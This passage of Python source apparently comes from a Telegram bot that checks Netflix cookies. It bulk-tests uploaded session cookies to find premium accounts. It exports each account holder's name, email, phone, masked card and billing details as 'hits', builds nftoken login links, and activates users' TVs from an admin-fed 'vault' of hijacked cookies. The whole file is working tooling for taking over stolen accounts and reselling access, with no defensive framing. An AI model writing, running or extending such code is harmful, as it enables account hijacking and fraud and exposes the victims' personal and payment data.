                    f"<tg-emoji emoji-id=\"5258477770735885832\">📄</tg-emoji> Please upload your <b>.txt</b>, <b>.json</b>, or <b>.zip</b> file.\n"
                    f"{SPACER}"
                    f"</i></blockquote>"
                )
                await context.bot.send_message(chat_id, card_up, parse_mode='HTML')

async def tv_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    msg_id = update.message.message_id
    
    args = context.args
    if not args:
        await update.message.reply_text("❌ Usage: <code>/tv 12345678</code>\n\nGet the 8-digit code from your TV screen.", parse_mode='HTML', reply_to_message_id=msg_id)
        return
    
    tv_code = re.sub(r'\D', '', args[0])
    if len(tv_code) != 8:
        await update.message.reply_text("❌ TV code must be exactly 8 digits!", parse_mode='HTML', reply_to_message_id=msg_id)
        return
    
    vault_count = count_vault_cookies()
    if vault_count == 0:
        await update.message.reply_text("😔 <b>No cookies in vault!</b>\n\nAdmin needs to upload cookies using /upload command.", parse_mode='HTML', reply_to_message_id=msg_id)
        return
    
    status_msg = await update.message.reply_text(
        f"<b><tg-emoji emoji-id=\"5807868868886009920\">🏠</tg-emoji> Starting TV Login...</b>\n\n"
        f"<blockquote><i>"
        f"<tg-emoji emoji-id=\"5422683699130933153\">🪪</tg-emoji> <b>Code:</b> <code>{tv_code}</code>\n"
        f"<tg-emoji emoji-id=\"5807465992363710697\">💎</tg-emoji> <b>Vault:</b> {vault_count} cookies\n"
        f"{SPACER}"
        f"</i></blockquote>",
        parse_mode='HTML', reply_to_message_id=msg_id)
    
    stop_anim = asyncio.Event()
    anim_task = asyncio.create_task(animate_message(context, chat_id, status_msg.message_id, stop_anim))
    
    result = await asyncio.to_thread(process_tv_login, tv_code)
    
    stop_anim.set()
    await asyncio.sleep(0.3)
    
    with tv_stats_lock:
        tv_stats["total_logins"] += 1
        if result["success"]:
            tv_stats["successful"] += 1
            resp = (f"<b><tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> TV ACTIVATED SUCCESSFULLY!</b>\n\n"
                   f"<blockquote><i>"
                   f"<tg-emoji emoji-id=\"5422683699130933153\">🪪</tg-emoji> <b>Code:</b> <code>{tv_code}</code>\n"
                   f"<tg-emoji emoji-id=\"5449829434334912605\">🇺🇿</tg-emoji> <b>Country:</b> {result.get('country', 'N/A')}\n"
                   f"<tg-emoji emoji-id=\"5874948844935974490\">⭐️</tg-emoji> <b>Plan:</b> {result.get('plan', 'N/A')}\n\n"
                   f"Your TV is ready to watch Netflix! 🍿\n"
                   f"{SPACER}"
                   f"</i></blockquote>\n"
                   f"<blockquote expandable><i>{WATERMARK}</i></blockquote>")
        elif result.get("error") == "no_cookies_left":
            tv_stats["failed"] += 1
            resp = "<b><tg-emoji emoji-id=\"5465665476971471368\">❌</tg-emoji> All cookies exhausted!</b>\n\nNo more cookies in vault. Wait for admin."
        elif result.get("error") == "all_cookies_failed":
            tv_stats["failed"] += 1
            tried = result.get('tried_countries', [])
            resp = (f"<b><tg-emoji emoji-id=\"5465665476971471368\">❌</tg-emoji> All cookies failed!</b>\n\n"
                   f"Tried {len(tried)} cookies.\nVault is now empty.")
        elif "Invalid" in str(result.get("error", "")) or "expired" in str(result.get("error", "")).lower():
            tv_stats["codes_rejected"] += 1
            resp = (f"<b><tg-emoji emoji-id=\"5258474669769497337\">⚠️</tg-emoji> Invalid or Expired TV Code</b>\n\n"
                   f"Code: <code>{tv_code}</code>\n<i>Please check your TV screen for a fresh code.</i>")
        else:
            tv_stats["codes_rejected"] += 1
            resp = f"<b><tg-emoji emoji-id=\"5465665476971471368\">❌</tg-emoji> Activation Failed</b>\n\n⚠️ {result.get('error', 'Unknown error')}"
    
    await status_msg.edit_text(resp, parse_mode='HTML')

async def upload_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id not in ADMIN_IDS:
        await update.message.reply_text("🚫 Admin only!")
        return
    
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await update.message.reply_text("📎 Reply to a ZIP file with <code>/upload</code>", parse_mode='HTML')
        return
    
    doc = update.message.reply_to_message.document
    if not doc.file_name.lower().endswith('.zip'):
        await update.message.reply_text("❌ Only .zip files accepted!")
        return
    
    status_msg = await update.message.reply_text("📥 Downloading...")
    try:
        file = await context.bot.get_file(doc.file_id)
        zip_bytes = await file.download_as_bytearray()
        await status_msg.edit_text("📂 Extracting cookies...")
        
        os.makedirs(COOKIES_DIR, exist_ok=True)
        added, skipped = 0, 0
        
        with zipfile.ZipFile(io.BytesIO(zip_bytes), 'r') as zf:
            for name in zf.namelist():
                if name.endswith('/') or name.startswith('__MACOSX') or name.startswith('.'):
                    continue
                if not name.lower().endswith(('.txt', '.json')):
                    skipped += 1
                    continue
                try:
                    content = zf.read(name).decode('utf-8', errors='ignore')
                    cookies = extract_cookie_dict_tv(content)
                    if not cookies or not cookies.get('NetflixId'):
                        skipped += 1
                        continue
                    
                    base = os.path.basename(name)
                    safe = re.sub(r'[<>:"/\\|?*]', '_', base)
                    dest = os.path.join(COOKIES_DIR, safe)
                    if os.path.exists(dest):
                        suf = ''.join(random.choices(string.ascii_uppercase + string.digits, k=5))
                        n, e = os.path.splitext(safe)
                        dest = os.path.join(COOKIES_DIR, f"{n}_{suf}{e}")
                    with open(dest, 'w', encoding='utf-8') as f:
                        f.write(content)
                    added += 1
                except:
                    skipped += 1
        
        await status_msg.edit_text(
            f"<b><tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> Upload Complete!</b>\n\n"
            f"📥 Added: <b>{added}</b> cookies\n⏭️ Skipped: <b>{skipped}</b>\n🍪 Total in vault: <b>{count_vault_cookies()}</b>",
            parse_mode='HTML')
    except Exception as e:
        await status_msg.edit_text(f"❌ Error: {str(e)}")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id not in ADMIN_IDS:
        await update.message.reply_text("🚫 Admin only!")
        return
    
    with tv_stats_lock:
        msg = (f"<b><tg-emoji emoji-id=\"5431577498364158238\">📊</tg-emoji> TV Login Stats (All Time)</b>\n\n"
               f"<blockquote><i>"
               f"🍪 Vault: <b>{count_vault_cookies()}</b>\n"
               f"🎬 Attempts: <b>{tv_stats['total_logins']}</b>\n"
               f"✅ Successful: <b>{tv_stats['successful']}</b>\n"
               f"❌ Failed: <b>{tv_stats['failed']}</b>\n"
               f"🚫 Rejected: <b>{tv_stats['codes_rejected']}</b>\n"
               f"{SPACER}"
               f"</i></blockquote>\n"
               f"<blockquote expandable><i>{WATERMARK}</i></blockquote>")
    await update.message.reply_text(msg, parse_mode='HTML')

async def file_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    user_id = update.effective_user.id
    async with user_locks[user_id]:
        if user_id not in user_state:
            user_state[user_id] = {'mode': 'check', 'cookies': [], 'stop': False, 'busy': False}
        if user_state[user_id].get('busy'):
            await update.message.reply_html("⚠️ Already processing. Stop first.", reply_markup=STOP_MARKUP)
            return
        
        mode = user_state[user_id].get('mode', 'check')
        file = await update.message.document.get_file()
        ext = update.message.document.file_name.lower()
        
        with tempfile.TemporaryDirectory() as td:
            tp = os.path.join(td, update.message.document.file_name)
            await file.download_to_drive(tp)
            with open(tp, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            
            if mode == "clean":
                await clean_cookies_process(update.effective_chat.id, content, user_id, context, update.message.document.file_name)
                return
            
            cookies = []
            if ext.endswith('.zip'):
                cookies = await extract_cookies_from_zip(tp)
            else:
                c = parse_cookie_file(content)
                for idx, (bn, cc) in enumerate(c):
                    if cc.get('NetflixId'):  
                        cookies.append((f"{safe_filename(update.message.document.file_name)}_{idx}", cc))
            
            seen, dedup = set(), []
            for nm, ck in cookies:
                h = hashlib.sha256(json.dumps(ck, sort_keys=True).encode()).hexdigest()
                if h not in seen:
                    seen.add(h)
                    dedup.append((nm, ck))
            
            if not dedup:
                await update.message.reply_text("❌ No valid Netflix cookies found in file!")
                return
            
            user_state[user_id]['cookies'] = dedup
            mode_text = {"check": "Account Check", "nftoken": "NFToken Generation"}.get(mode, mode)
            await update.message.reply_html(
                f"<b><tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> Loaded {len(dedup)} unique cookies!</b>\nMode: <b>{mode_text}</b>\n\nPress below to start.",
                reply_markup=CHECK_MARKUP)

async def start_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    chat_id = query.message.chat_id
    async with user_locks[user_id]:
        cookies = user_state.get(user_id, {}).get('cookies', [])
        if not cookies:
            await query.answer("No cookies! Upload first.")
            return
        if user_state.get(user_id, {}).get('busy'):
            await query.answer("Already running!")
            return
        
        user_state[user_id]['stop'] = False
        user_state[user_id]['busy'] = True
        mode = user_state[user_id].get('mode', 'check')
        
        user_tasks[user_id] = context.application.create_task(
            process_cookies(chat_id, cookies, user_id, context, mode))
        await query.answer(f"Started checking {len(cookies)} cookies!")

async def stop_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    async with user_locks[user_id]:
        if user_id in user_tasks:
            user_tasks[user_id].cancel()
        user_state[user_id]['busy'] = False
        user_state[user_id]['stop'] = True
        await query.answer("Stopped!")

async def get_hits(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    hits = user_state.get(user_id, {}).get('final_hits') or user_state.get(user_id, {}).get('live_hits', OrderedDict())
    if not hits:
        await query.answer("No hits yet!")
        return
    mode = user_state.get(user_id, {}).get('mode', 'check')
    all_c = []
    for idx, (nm, dd) in enumerate(hits.items(), 1):
        if mode == 'nftoken':
            ti = dd.get('token_info', {})
            all_c.append(build_nftoken_str(dd, idx))
        else:
            all_c.append(build_export_str(dd, idx))
    buf = io.BytesIO(("\n\n".join(all_c)).encode("utf-8"))
    await context.bot.send_document(query.message.chat_id, document=InputFile(buf, filename=f"Current_Hits_{len(hits)}.txt"), 
                                   caption=f"📋 {len(hits)} hits found so far\n{WATERMARK}")
    await query.answer(f"Sent {len(hits)} hits!")

async def clean_cookies_process(chat_id, content, user_id, context, filename):
    progress_msg = await context.bot.send_message(chat_id, "<b>🧹 Cleaning Cookies</b>\n<code>○○○○○</code>  Analyzing...", parse_mode='HTML')
    try:
        parsed = parse_cookie_file(content)
        if not parsed:
            await progress_msg.edit_text("<b>🧹 Cleaning Cookies</b>\n<code>○○○○○</code>  ❌ No Netflix cookies found!", parse_mode='HTML')
            return
        
        seen, unique = set(), []
        for name, cd in parsed:
            h = hashlib.sha256(json.dumps(cd, sort_keys=True).encode()).hexdigest()
            if h not in seen:
                seen.add(h)
                unique.append((name, cd))
        
        zip_buffer = io.BytesIO()
        valid = 0
        with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
            for idx, (_, cd) in enumerate(unique, 1):
                if cd.get('NetflixId'):
                    valid += 1
                    expiry = int(time.time()) + 180 * 24 * 3600
                    lines = ["# Netscape HTTP Cookie File"]
                    for n, v in cd.items():
                        lines.append(f".netflix.com\tTRUE\t/\t{'TRUE' if n == 'SecureNetflixId' else 'FALSE'}\t{expiry}\t{n}\t{v}")
                    zf.writestr(f"Netflix_Cookie_{idx}.txt", "\n".join(lines))
        
        if valid > 0:
            zip_buffer.seek(0)
            await context.bot.send_document(chat_id,
                document=InputFile(zip_buffer, filename=f"Cleaned_{safe_filename(filename or 'cookies')}.zip"),
                caption=f"<b><tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> Cleaned!</b>\n📊 Found: {len(parsed)} | Unique: {len(unique)} | Valid: {valid}\n{WATERMARK}",
                parse_mode='HTML')
        else:
            await context.bot.send_message(chat_id, "❌ No valid Netflix cookies after cleaning!", parse_mode='HTML')
        await progress_msg.delete()
    except Exception as e:
        await progress_msg.edit_text(f"<b>🧹 Error:</b> {str(e)}", parse_mode='HTML')

async def process_cookies(chat_id, cookies, user_id, context, mode):
    checked, hits, fails, free = 0, 0, 0, 0
    total = len(cookies)
    mode_text = {"check": "🔍 Account Check", "nftoken": "🔑 NF Token Generation"}.get(mode, mode)
    
    progress_msg = await context.bot.send_message(chat_id,
        f"<b>{mode_text}</b>\n<code>{'○'*dot_length}</code>  0/{total}\n" + 
        ("Hits: <b>0</b> | Free: <b>0</b> | Fails: <b>0</b>" if mode == 'check' else "Tokens: <b>0</b> | Failed: <b>0</b>"),
        parse_mode='HTML', reply_markup=STOP_MARKUP)
    
    preview_msg = await context.bot.send_message(chat_id, "<b>📋 Preview will appear here...</b>", parse_mode='HTML')
    
    if user_id not in user_executors:
        user_executors[user_id] = ThreadPoolExecutor(max_workers=MAX_WORKERS)
    executor = user_executors[user_id]
    
    live_hits = OrderedDict()
    user_state[user_id]['live_hits'] = live_hits
    user_state[user_id]['hits_tmp'] = tempfile.mktemp(prefix="nf_")
    
    last_update_time = 0

    try:
        with open(user_state[user_id]['hits_tmp'], "w", encoding='utf-8') as ftmp:
            for batch_start in range(0, total, BATCH_SIZE):
                batch = cookies[batch_start:batch_start + BATCH_SIZE]
                if user_state.get(user_id, {}).get('stop'):
                    break

                loop = asyncio.get_running_loop()
                futures = []
                for nm, ck in batch:
                    fn = generate_nftoken if mode == 'nftoken' else check_netflix_cookie
                    futures.append(asyncio.wait_for(loop.run_in_executor(executor, fn, ck), timeout=35))
                
                try:
                    results = await asyncio.gather(*futures, return_exceptions=True)
                except asyncio.CancelledError:
                    break
                
                if user_state.get(user_id, {}).get('stop'):
                    break
                
                for i, result in enumerate(results):
                    checked += 1
                    if isinstance(result, Exception):
                        fails += 1
                        continue
                    
                    if mode == 'nftoken':
                        td, err = result
                        if td:
                            hits += 1
                            live_hits[f"Token_{hits}"] = {'token_info': td, 'source': batch[i][0]}
                            if len(live_hits) > MAX_LIVE_HITS:
                                live_hits.popitem(last=False)
                            ftmp.write(json.dumps({'token': td['token'], 'expires': td['expires']}) + "\n")
                            ftmp.flush()
                        else:
                            fails += 1
                    else:
                        if result.get("ok"):
                            if result.get("premium"):
                                hits += 1
                                live_hits[f"Hit_{hits}"] = result
                                if len(live_hits) > MAX_LIVE_HITS:
                                    live_hits.popitem(last=False)
                                ftmp.write(json.dumps(result, default=str) + "\n")
                                ftmp.flush()
                            else:
                                free += 1
                        else:
                            fails += 1

                current_time = time.time()
                if current_time - last_update_time > 1.5 or checked >= total:
                    last_update_time = current_time
                    dd = min(dot_length, checked * dot_length // total) if total > 0 else dot_length
                    db = '●' * dd + '○' * (dot_length - dd)
                    
                    if mode == 'nftoken':
                        nt = f"<b>{mode_text}</b>\n<code>{db}</code>  {checked}/{total}\nTokens: <b>{hits}</b> | Failed: <b>{fails}</b>"
                    else:
                        nt = f"<b>{mode_text}</b>\n<code>{db}</code>  {checked}/{total}\nHits: <b>{hits}</b> | Free: <b>{free}</b> | Fails: <b>{fails}</b>"
                    
                    try:
                        await context.bot.edit_message_text(chat_id=chat_id, message_id=progress_msg.message_id, text=nt, parse_mode='HTML', reply_markup=STOP_MARKUP)
                    except:
                        pass

                if live_hits and mode == 'check':
                    last_hit = list(live_hits.values())[-1]
                    try:
                        prev = (f"<b><tg-emoji emoji-id=\"5431577498364158238\">📊</tg-emoji> Latest Hit (#{hits}):</b>\n"
                                f"<blockquote><i>"
                                f"Name: {scrub_text(clean_unicode(last_hit.get('name','')))}\n"
                                f"Plan: {clean_unicode(last_hit.get('plan',''))}\n"
                                f"Country: {clean_unicode(last_hit.get('country',''))}\n"
                                f"Email: {scrub_text(clean_unicode(last_hit.get('email','')))}\n"
                                f"Quality: {clean_unicode(last_hit.get('video_quality',''))}\n"
                                f"Streams: {clean_unicode(last_hit.get('max_streams',''))}\n"
                                f"Price: {clean_unicode(last_hit.get('plan_price',''))}\n"
                                f"{SPACER}"
                                f"</i></blockquote>")
                        await context.bot.edit_message_text(chat_id=chat_id, message_id=preview_msg.message_id, text=prev, parse_mode='HTML')
                    except:
                        pass
        
    except (asyncio.CancelledError, asyncio.TimeoutError):
        pass
    finally:
        async with user_locks[user_id]:
            user_state[user_id]['busy'] = False
            user_state[user_id]['stop'] = False
            if user_id in user_executors:
                user_executors[user_id].shutdown(wait=False)
                del user_executors[user_id]
            if user_id in user_tasks:
                del user_tasks[user_id]
        await context.bot.send_message(chat_id, "✅ Processing complete!")
    
    if hits:
        user_state[user_id]['final_hits'] = OrderedDict(live_hits)
        msg = (f"<b><tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> Done!</b>\n\nChecked: <b>{checked}</b>\n" + 
               (f"Tokens: <b>{hits}</b> | Failed: <b>{fails}</b>" if mode == 'nftoken' 
                else f"Hits (Premium): <b>{hits}</b>\nFree: <b>{free}</b>\nFailed: <b>{fails}</b>") + 
               "\n\n<b>Select result format:</b>")
        await context.bot.send_message(chat_id, msg, parse_mode='HTML', reply_markup=RESULT_MARKUP)
    else:
        msg = (f"<b><tg-emoji emoji-id=\"5465665476971471368\">❌</tg-emoji> Done!</b>\n\nChecked: <b>{checked}</b>\n" +
               (f"Tokens: 0 | Failed: <b>{fails}</b>" if mode == 'nftoken'
                else f"Hits: 0\nFree: <b>{free}</b>\nFailed: <b>{fails}</b>") +
               "\n\n❌ No premium hits found.")
        await context.bot.send_message(chat_id, msg, parse_mode='HTML')

async def send_result_txt(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    hits = user_state.get(user_id, {}).get('final_hits', OrderedDict())
    mode = user_state.get(user_id, {}).get('mode', 'check')
    
    if not hits:
        await query.answer("No results available!")
        return
    
    all_c = []
    tmp_path = user_state.get(user_id, {}).get('hits_tmp')
    if tmp_path and os.path.exists(tmp_path):
        with open(tmp_path, encoding='utf-8') as f:
            for idx, line in enumerate(f, 1):
                data = json.loads(line)
                all_c.append(build_nftoken_str_from_data(data, idx) if mode == 'nftoken' else build_export_str_from_data(data, idx))
    else:
        for idx, (nm, dd) in enumerate(hits.items(), 1):
            all_c.append(build_nftoken_str(dd, idx) if mode == 'nftoken' else build_export_str(dd, idx))
    
    buf = io.BytesIO(("\n\n".join(all_c)).encode("utf-8"))
    fn = "NF_Tokens.txt" if mode == 'nftoken' else "Netflix_Hits.txt"
    await context.bot.send_document(query.message.chat_id, document=InputFile(buf, filename=fn), caption=f"📄 All {len(all_c)} results\n{WATERMARK}")
    await query.answer(f"Sent {len(all_c)} results!")

async def send_result_zip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    hits = user_state.get(user_id, {}).get('final_hits', OrderedDict())
    mode = user_state.get(user_id, {}).get('mode', 'check')
    
    if not hits:
        await query.answer("No results available!")
        return
    
    buf = io.BytesIO()
    tmp_path = user_state.get(user_id, {}).get('hits_tmp')
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as zf:
        if tmp_path and os.path.exists(tmp_path):
            with open(tmp_path, encoding='utf-8') as f:
                for idx, line in enumerate(f, 1):
                    data = json.loads(line)
                    c = build_nftoken_str_from_data(data, idx) if mode == 'nftoken' else build_export_str_from_data(data, idx)
                    zf.writestr(f"{'nftoken' if mode == 'nftoken' else 'cookie'}_{idx}_@Poriot_ke.txt", c)
        else:
            for idx, (nm, dd) in enumerate(hits.items(), 1):
                c = build_nftoken_str(dd, idx) if mode == 'nftoken' else build_export_str(dd, idx)
                zf.writestr(f"{'nftoken' if mode == 'nftoken' else 'cookie'}_{idx}_@Poriot_ke.txt", c)
    
    buf.seek(0)
    fn = "NF_Tokens.zip" if mode == 'nftoken' else "Netflix_Hits.zip"
    await context.bot.send_document(query.message.chat_id, document=InputFile(buf, filename=fn), caption=f"📦 All results as .zip\n{WATERMARK}")
    await query.answer("Sent!")

def build_export_str(dd, idx):
    d = [f"========== HIT #{idx} =========="]
    for key, label in [('name','Name'),('email','Email'),('country','Country'),
                        ('plan','Plan'),('plan_price','Plan Price'),('member_since','Member Since'),
                        ('next_billing','Next Billing'),('payment_method','Payment'),('masked_card','Card'),
                        ('phone','Phone'),('phone_verified','Phone Verified'),('email_verified','Email Verified'),
                        ('video_quality','Quality'),('max_streams','Streams'),('on_payment_hold','On Hold'),
                        ('extra_member','Extra Member'),('membership_status','Status'),('profiles','Profiles'),
                        ('user_guid','GUID')]:
        d.append(f"{label}: {safe_html(dd.get(key,'Unknown'))}")
    
    cd = dd.get('cookie', {})
    ns = dict_to_netscape(cd) if isinstance(cd, dict) else str(cd)
    return "\n".join(d) + "\n\nNetscape Cookie ↓\n" + ns + f"\n\n{WATERMARK}"

def build_export_str_from_data(data, idx):
    return build_export_str(data, idx)

def build_nftoken_str(dd, idx):
    ti = dd.get('token_info', {})
    return (f"========== TOKEN #{idx} ==========\n"
            f"Token: {ti.get('token','N/A')}\n"
            f"<tg-emoji emoji-id=\"5451732530048802485\">⏳</tg-emoji> Expires: {ti.get('expires','N/A')}\n\n"
            f"<tg-emoji emoji-id=\"5258260149037965799\">📱</tg-emoji> Phone: https://www.netflix.com/unsupported?nftoken={ti.get('token','')}\n"
            f"<tg-emoji emoji-id=\"5874948844935974490\">🖥️</tg-emoji> Desktop: https://www.netflix.com/browse?nftoken={ti.get('token','')}\n"
            f"<tg-emoji emoji-id=\"5807868868886009920\">📺</tg-emoji> TV: https://www.netflix.com/tv8?nftoken={ti.get('token','')}\n\n{WATERMARK}")

def build_nftoken_str_from_data(data, idx):
    return (f"========== TOKEN #{idx} ==========\n"
            f"Token: {data.get('token','N/A')}\n"
            f"<tg-emoji emoji-id=\"5451732530048802485\">⏳</tg-emoji> Expires: {data.get('expires','N/A')}\n\n"
            f"<tg-emoji emoji-id=\"5258260149037965799\">📱</tg-emoji> Phone: https://www.netflix.com/unsupported?nftoken={data.get('token','')}\n"
            f"<tg-emoji emoji-id=\"5874948844935974490\">🖥️</tg-emoji> Desktop: https://www.netflix.com/browse?nftoken={data.get('token','')}\n"
            f"<tg-emoji emoji-id=\"5807868868886009920\">📺</tg-emoji> TV: https://www.netflix.com/tv8?nftoken={data.get('token','')}\n\n{WATERMARK}")

if __name__ == "__main__":
    os.makedirs(COOKIES_DIR, exist_ok=True)
    print("=" * 50)
    print("  Netflix Multi-Tool Bot - PREMIUM EMOJIS FULLY INTEGRATED")
    print("=" * 50)
    print(f"  Vault cookies: {count_vault_cookies()}")
    print(f"  Proxies: {len(proxies_list)}")
    print(f"  Made By 👑 𝙋𝙊𝙍𝙄𝙊𝙏_𝙆𝙀 👑 | @Poriot_ke")
    print("=" * 50)
    
    app = ApplicationBuilder().token(TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("tv", tv_command))
    app.add_handler(CommandHandler("upload", upload_command))
    app.add_handler(CommandHandler("stats", stats_command))

    app.add_handler(CallbackQueryHandler(mode_button, pattern="^mode_(check|nftoken|clean|tvlogin)$"))
    app.add_handler(CallbackQueryHandler(start_check, pattern="^start_check$"))
    app.add_handler(CallbackQueryHandler(stop_check, pattern="^stop_check$"))
    app.add_handler(CallbackQueryHandler(get_hits, pattern="^get_hits$"))
    app.add_handler(CallbackQueryHandler(send_result_txt, pattern="^result_txt$"))
    app.add_handler(CallbackQueryHandler(send_result_zip, pattern="^result_zip$"))
    app.add_handler(MessageHandler(filters.Document.ALL & ~filters.COMMAND, file_upload))
    
    app.run_polling(allowed_updates=Update.ALL_TYPES)
